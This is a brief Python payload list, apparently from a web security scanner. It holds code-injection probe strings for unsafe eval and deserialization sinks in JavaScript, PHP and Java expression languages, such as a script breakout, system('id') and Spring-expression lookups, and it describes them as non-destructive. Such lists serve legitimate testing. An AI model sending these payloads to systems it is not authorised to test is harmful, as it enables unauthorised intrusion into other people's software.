# payloads/rce.py
"""
RCE indicator strings for unsafe eval/deserialize sinks (JS/PHP/Java).
Non-destructive; intended to prove code path, not execute OS commands.
"""

rce_payloads = [
    # JavaScript
    "');globalThis.alert?.(1);//",
    "require('child_process')",
    "process.mainModule",

    # PHP
    "phpinfo()",
    "assert(1==1)",
    "system('id')",

    # Java / EL / OGNL
    "${7*7}",
    "${T(java.lang.System).getProperty('os.name')}",
    "java.lang.Runtime",
]
